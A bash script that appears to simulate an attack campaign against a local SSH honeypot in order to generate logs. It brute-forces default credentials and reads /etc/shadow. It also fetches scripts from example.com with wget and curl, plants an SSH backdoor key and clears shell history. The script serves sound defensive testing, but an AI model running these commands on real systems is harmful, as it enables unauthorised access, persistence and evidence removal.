#!/usr/bin/env bash
# =============================================================================
# Automated Honeypot Attack Simulation Script
# Simulates:
#  1. Credential Brute-Force & Dictionary Attacks
#  2. Successful Intrusion & System Reconnaissance
#  3. Malware Staging / Dropper Simulation
#  4. Persistence Establishment & Anti-Forensics
# =============================================================================

set -e

PORT=2222
TARGET="127.0.0.1"

echo "=========================================================="
echo " [!] Launching Simulated Cyber Attack Campaign against Honeypot"
echo "=========================================================="

# -----------------------------------------------------------------------------
# PHASE 1: Credential Stuffing & Dictionary Brute-Force
# -----------------------------------------------------------------------------
echo "[*] Phase 1: Initiating automated credential stuffing wave..."

CREDENTIALS=(
    "root:123456"
    "admin:admin123"
    "user:password"
    "support:support"
    "postgres:postgres"
    "oracle:oracle123"
    "ubuntu:ubuntu"
    "test:test"
    "git:git"
    "guest:12345"
)

for cred in "${CREDENTIALS[@]}"; do
    user="${cred%%:*}"
    pass="${cred##*:}"
    echo "  [-] Testing credential trial -> $user:$pass"
    sshpass -p "$pass" ssh -o StrictHostKeyChecking=no \
                           -o UserKnownHostsFile=/dev/null \
                           -o ConnectTimeout=3 \
                           -p $PORT "$user@$TARGET" "exit" >/dev/null 2>&1 || true
    sleep 0.3
done

echo "[OK] Phase 1 completed: Credential stuffing attempts logged."

# -----------------------------------------------------------------------------
# PHASE 2: Successful Breach & Post-Exploitation Reconnaissance
# -----------------------------------------------------------------------------
echo "[*] Phase 2: Simulating successful breach (root:admin)..."

RECON_COMMANDS="
echo '=== Compromise Established ===';
whoami;
id;
uname -a;
cat /etc/issue;
cat /etc/os-release;
lscpu;
free -m;
df -h;
ip addr;
cat /etc/passwd;
cat /etc/shadow;
ps aux | head -n 15;
crontab -l;
uptime;
"

sshpass -p "admin" ssh -o StrictHostKeyChecking=no \
                       -o UserKnownHostsFile=/dev/null \
                       -p $PORT "root@$TARGET" "$RECON_COMMANDS" 2>&1 || true

echo "[OK] Phase 2 completed: Reconnaissance commands executed."

# -----------------------------------------------------------------------------
# PHASE 3: Malware Staging, Dropper & Execution
# -----------------------------------------------------------------------------
echo "[*] Phase 3: Simulating malware staging and dropper..."

MALWARE_COMMANDS="
cd /tmp;
echo '[+] Staging crypto-miner botnet payload...';
wget -q http://example.com/xmrig_miner.sh || true;
curl -s http://example.com/botnet_c2.sh -o c2.sh || true;
echo '#!/bin/bash' > c2.sh;
echo 'while true; do echo mining...; sleep 60; done' >> c2.sh;
chmod +x c2.sh;
./c2.sh &
sleep 1;
"

sshpass -p "admin" ssh -o StrictHostKeyChecking=no \
                       -o UserKnownHostsFile=/dev/null \
                       -p $PORT "root@$TARGET" "$MALWARE_COMMANDS" 2>&1 || true

echo "[OK] Phase 3 completed: Malware dropper and execution logged."

# -----------------------------------------------------------------------------
# PHASE 4: Persistence, Credential Harvesting & Anti-Forensics
# -----------------------------------------------------------------------------
echo "[*] Phase 4: Simulating backdoor persistence & anti-forensics..."

PERSISTENCE_COMMANDS="
mkdir -p /root/.ssh;
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMaliciousThreatActorBackdoorKey root@adversary-c2' >> /root/.ssh/authorized_keys;
cat /root/.ssh/authorized_keys;
cat /root/.bash_history;
history -c;
rm -f /tmp/c2.sh;
exit;
"

sshpass -p "admin" ssh -o StrictHostKeyChecking=no \
                       -o UserKnownHostsFile=/dev/null \
                       -p $PORT "root@$TARGET" "$PERSISTENCE_COMMANDS" 2>&1 || true

echo "[OK] Phase 4 completed: Persistence and anti-forensics logged."
echo "=========================================================="
echo "[OK] Attack simulation completed."
echo "=========================================================="
